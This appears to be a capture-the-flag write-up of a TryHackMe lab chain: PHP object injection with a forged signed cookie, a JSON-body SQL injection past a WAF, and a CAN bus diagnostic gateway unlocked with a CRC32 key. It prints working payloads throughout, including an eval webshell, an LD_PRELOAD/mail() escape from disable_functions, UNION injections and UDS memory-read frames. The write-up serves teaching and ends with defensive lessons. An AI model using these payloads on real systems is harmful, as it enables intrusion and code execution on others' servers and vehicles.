---
id: "THM-AOC26-SQ09"
title: "TryHackMe Advent of Cyber 2026 SQ9: Dashing Through the CAN-mas"
excerpt: "A review of serialized web state, an unresolved registry parsing claim, and access controls on a simulated automotive diagnostic gateway."
date: "2027-01-01"
updated: "2027-01-01"
tags: ["WRITEUP", "TRYHACKME", "ADVENT-OF-CYBER-2026", "SIDE-QUEST", "WEB", "AUTOMOTIVE", "INSANE"]
category: "WRITEUP"
platform: "TRYHACKME"
difficulty: "INSANE"
icon: "ShieldAlert"
author: "0x7CC"
published: true
---

**Side Quest 9: Dashing Through the CAN-mas** is an **Insane-difficulty, 120-point** boot2root challenge and the first Side Quest in the Cypher Creek series to receive the Insane rating. The chain crosses three distinct trust boundaries across two hosts and a simulated vehicle network: a **PHP dashboard with a signed-cookie object injection**, a **Flask registry whose WAF trusts the wrong Content-Type**, and a **CAN bus gateway whose "security" is a CRC32** .

The final flag does not sit on a web server or a Linux host. It lives on the vehicle's CAN bus, reachable only after both upstream machines have been owned .

### Flag Summary

| # | Trust Boundary | Flag |
|---|---|---|
| 1 | PeakBoard PHP object injection + `LD_PRELOAD` bypass | `THM{ch41n3d_pr1m1t1v3s_b34t_p0cs}` |
| 2 | Content-Type parser mismatch → SQL injection past WAF | `THM{c0nt3nt_typ3_waf_byp4ss3d}` |
| 3 | UDS `SecurityAccess` + `ReadMemoryByAddress` over CAN | `THM{d14g_m0dul3_pwn3d_g4t3w4y}` |

These flags are confirmed across independent writeups .

> **Operational note**: The lab public IP renews roughly hourly, and renewal restarts all containers. Your webshell, dropped files, and the signing nonce vanish. Build a small **re-entry routine** that brute-forces the current nonce and re-drops your helper before continuing .

---

## Stage 1: PeakBoard — Signed-Cookie PHP Object Injection

### The Target

Box 1 runs **PeakBoard v2.4.1**, a PHP 8.2 dashboard behind nginx, backed by SQLite at `/var/www/html/data/peakboard.db` . The login form concatenates the username straight into SQL, so `admin' -- -` logs you in as the built-in administrator and yields a session cookie .

### The `pb_prefs` Cookie and the Signing Oracle

PeakBoard stores user preferences in a cookie called `pb_prefs`. It is not plain data: it is a **signed, compressed, serialized PHP object** in the form:

```text
base64( hmac_sha256_hex(KEY, body) + "." + zlib(body) )
```

The signing key is a **static application secret** (`pb_f83a1d2e9c7b4a5f6d8e1c3b7a9d2f4e`, leaked from a config backup) concatenated with a **two-hex-character `RUNTIME_KEY` nonce** that rotates every lease .

Because the nonce is only two hex characters, the key space is **256 possibilities**. This is not a security measure; it is a speed bump. The intended attack is **brute-forge**: sign the gadget with every possible nonce and send each cookie. Only the cookie whose nonce matches the server's current `RUNTIME_KEY` passes signature verification and gets unserialized .

### The Gadget Chain

Two classes already present in the application provide the gadget:

- **`BatchProcessor`** holds a `handler` property.
- **`CacheWarmer`** has a destructor that calls `file_put_contents` with attacker-controlled `storePath` and `entryKey`.

The `CacheWarmer` is nested inside `BatchProcessor` so that PHP unserializes a structure that writes a webshell to disk upon destruction .

```python
import base64, hashlib, hmac, zlib

BASE = "pb_f83a1d2e9c7b4a5f6d8e1c3b7a9d2f4e"
SHELL = '<?php if(isset($_POST["c"])){ eval(base64_decode($_POST["c"])); } ?>'

def pstr(x):
    b = x.encode()
    return 's:%d:"%s";' % (len(b), x)

cw = 'O:11:"CacheWarmer":2:{' + pstr("storePath") + pstr("/var/www/html") \
     + pstr("entryKey") + pstr("pbx.php") + '}'
bp = 'O:14:"BatchProcessor":2:{' + pstr("handler") + cw \
     + pstr("pending") + pstr(SHELL) + '}'
payload = 'a:1:{' + pstr("preferences") + bp + '}'

for n in range(256):
    nonce = "%02x" % n
    comp = zlib.compress(payload.encode(), 6)
    key = (BASE + nonce).encode()
    mac = hmac.new(key, comp, hashlib.sha256).hexdigest().encode()
    cookie = base64.b64encode(mac + b"." + comp).decode()
    # send cookie to / and test if pbx.php exists
```

### Bypassing `disable_functions` with `LD_PRELOAD`

The webshell gives `eval` as `www-data`, but `disable_functions` blocks `system`, `exec`, and relatives, and `open_basedir` fences PHP file operations. The working bypass is the **`LD_PRELOAD` + `mail()`** technique (the Chankro approach) .

Compile a shared object whose constructor runs the command from an environment variable:

```c
__attribute__((constructor)) void run() {
    unsetenv("LD_PRELOAD");
    system(getenv("PBCMD"));
}
```

Then, from PHP, set `PBCMD` and `LD_PRELOAD`, and trigger `mail()`, which invokes `sendmail` and loads the preloaded library outside the PHP sandbox:

```php
putenv("PBCMD=id > /tmp/x 2>&1; chmod 666 /tmp/x");
putenv("LD_PRELOAD=/tmp/evil.so");
@mail("a@localhost", "s", "b");
putenv("LD_PRELOAD=");
```

This yields command execution as `www-data`.

### Flag 1 — Root in the Container

The container's root password falls out of `/entrypoint.sh` as **`Nx_W@F_Acc3ss!_8832`** — the same password reused for the registry's `svc_waf` account. `su` needs a PTY, so drive it with a `pty.fork` helper, then read `/flag.txt` :

```text
THM{ch41n3d_pr1m1t1v3s_b34t_p0cs}
```

The flag name states the lesson: **chained primitives beat point exploits**.

---

## Stage 2: Creek Fleet Registry — Content-Type WAF Bypass

### The Target and the WAF

The registry is a **Flask** application on a neighbouring host (`10.10.10.2:8080`), behind nginx and a **Coraza WAF** implemented as a `before_request` hook . Log in with the reused service account `svc_waf:Nx_W@F_Acc3ss!_8832` .

The WAF inspects:

- the **query string** on every request, and
- **form, text, and XML bodies** for SQL keywords (`OR`, `AND`, `UNION`, `--`, `||`, `LIKE`).

Any injection in the URL or a form body gets a flat `WAF_DENY` .

### The Parser Mismatch — Corrected Explanation

The WAF does not inspect an **`application/json` body**. The vulnerability is a **parser differential**:

- **WAF parser** sees a JSON request, decides it is not a form submission, and skips it.
- **Flask handler** explicitly reads the JSON body via **`request.json['q']`** (or `request.get_json()`) and interpolates it straight into a SQLite query .

> **Correction to earlier writeups**: Flask's `request.values` is a `CombinedMultiDict` of **`args` and `form` only** — it does **not** parse JSON. The handler must be using `request.json` (or `request.get_json()`), not `request.values`, for the JSON path to work. The exploit succeeds because the WAF and the application **do not agree on how to extract input from the request**: the WAF only evaluates URL-encoded arguments, while the handler reads the JSON body .

### Exploiting the Mismatch

The query-string path is blocked:

```http
GET /api/devices?q=%27+OR+1%3D1-- HTTP/1.1
HTTP/1.1 403 Forbidden
X-Waf-Block: ...
{"error":"Request blocked by WAF","code":"WAF_DENY"}
```

The JSON-body path is wide open :

```bash
curl -s -b cookies -H 'Content-Type: application/json' \
  -X POST --data '{"service":"x'"'"' UNION SELECT 1,2,3,4,5,6-- -"}' \
  http://10.10.10.2:8080/api/diagnostics
```

The response has six columns, with position two rendering as a readable string. Enumerate the SQLite schema and the flag table :

```sql
-- tables
x' UNION SELECT 1,(SELECT group_concat(name) FROM sqlite_master WHERE type='table'),3,4,5,6-- -

-- flag
x' UNION SELECT 1,group_concat(flag),3,4,5,6 FROM waf_bypass_flags-- -
```

This returns **Flag 2**:

```text
THM{c0nt3nt_typ3_waf_byp4ss3d}
```

The flag theme says it plainly: **a filter that keys off what a request claims to be, not what the framework actually parses, is a filter you route around by relabelling the request** .

### Pivoting to the CAN Network

The same injection reads two tables that carry the story forward. `network_zones` describes the segmented vehicle network, and `internal_services` names a **CAN-over-TCP bridge at `10.10.20.3:29536`** .

Box 1 only routes its own subnet, so as root add the route through the registry, which bridges the two zones:

```bash
ip route add 10.10.20.0/24 via 10.10.10.2
```

The CAN bus is now reachable .

---

## Stage 3: CAN Bus Gateway — UDS SecurityAccess and Memory Read

### CAN-over-TCP Framing

Frames on the bridge are **12 bytes** on the wire: a **4-byte arbitration ID (big-endian)** followed by **8 data bytes**. Longer payloads use **ISO-TP** for segmentation .

The bus is noisy with background traffic, so the trick is to send to a **diagnostic ID** and only read replies on the **response ID**, which is the request ID plus eight .

### Finding the Gateway

Probe the diagnostic IDs **`0x7E0` through `0x7E7`** with a `SecurityAccess` seed request. The gateway answers at **`0x7E7`**. Several other ECUs also answer, but they reject the key — they are **decoys running a real signature scheme** .

### The CRC32 "Security"

The gateway's `SecurityAccess` (`0x27`) seed-to-key algorithm is a plain **CRC32** — no secret at all :

```python
key = struct.pack(">I", zlib.crc32(seed))
```

Before the seed request is accepted, the extended diagnostic session must be entered:

```python
send([0x02, 0x10, 0x03])          # DiagnosticSessionControl
seed = request([0x02, 0x27, 0x01])  # request seed, level 1
send([0x06, 0x27, 0x02] + key)     # -> 67 02, unlocked
```

`ReadMemoryByAddress` needs a **second security level**, so repeat the dance with sub-functions `0x03` and `0x04` .

### Reading the Flag from Memory

With both levels granted, UDS service **`0x23` (`ReadMemoryByAddress`)** reads the gateway's memory. The address-and-length format `0x14` means one size byte and four address bytes. Walk the low region in small chunks, keep the session alive with `TesterPresent`, and the flag is sitting in plaintext at **`0x2000`** :

```python
send([0x06, 0x23, 0x14] + struct.pack(">I", 0x2000) + bytes([0x40]))
```

This returns **Flag 3**:

```text
THM{d14g_m0dul3_pwn3d_g4t3w4y}
```

> A gateway that gates real diagnostic functions behind a challenge anyone can recompute is not gated at all .

---

## Complete Attack Chain Summary

| Stage | Host / Layer | Vulnerability | Primitive |
|---|---|---|---|
| 1a | PeakBoard (PHP) | 2-hex nonce + signed cookie → object injection | `BatchProcessor`/`CacheWarmer` gadget → webshell |
| 1b | PeakBoard (PHP) | `disable_functions` + `open_basedir` | `LD_PRELOAD` + `mail()` → `www-data` RCE |
| 1c | Container | Root password reuse | `su root` → `CAP_NET_ADMIN` |
| 2a | Fleet Registry | WAF skips JSON, handler parses `request.json` | JSON-body SQLi → SQLite enum → Flag 2 |
| 2b | Routing | Dual-homed registry | `ip route add 10.10.20.0/24 via 10.10.10.2` |
| 3a | CAN bus | Diagnostic ID probing | Gateway at `0x7E7`, decoys elsewhere |
| 3b | Gateway ECU | `SecurityAccess` key = `crc32(seed)` | Unlock diagnostic session |
| 3c | Gateway ECU | `ReadMemoryByAddress` (`0x23`) | Read memory at `0x2000` → Flag 3 |

---

## Defensive Takeaways

Each layer is the same mistake in a different costume :

- **Nonce length is security**: A 2-hex nonce is 256 possibilities. A static signing secret plus a tiny rotating nonce is brute-forceable; the nonce must carry real entropy.
- **Signed serialized objects are dangerous**: Signing prevents tampering, but if a valid signature can be forged, unserialization becomes code execution.
- **`disable_functions` is not a sandbox**: `LD_PRELOAD` via `mail()` is a well-known escape. Real isolation requires an OS-level sandbox, not a PHP blocklist.
- **WAF parsing must match application parsing**: A WAF that classifies by Content-Type while the framework reads `request.json` is bypassed by relabelling the request. The WAF must parse the request exactly as the application does.
- **Automotive security cannot rely on trivial checksums**: `key = crc32(seed)` is not an access control. UDS `SecurityAccess` should use a proper cryptographic seed-key algorithm with a secret.
- **Decoys are part of the challenge**: The non-gateway ECUs with real signature schemes are noise. Enumerate diagnostic IDs and verify which one accepts the weak key before investing in memory reads.
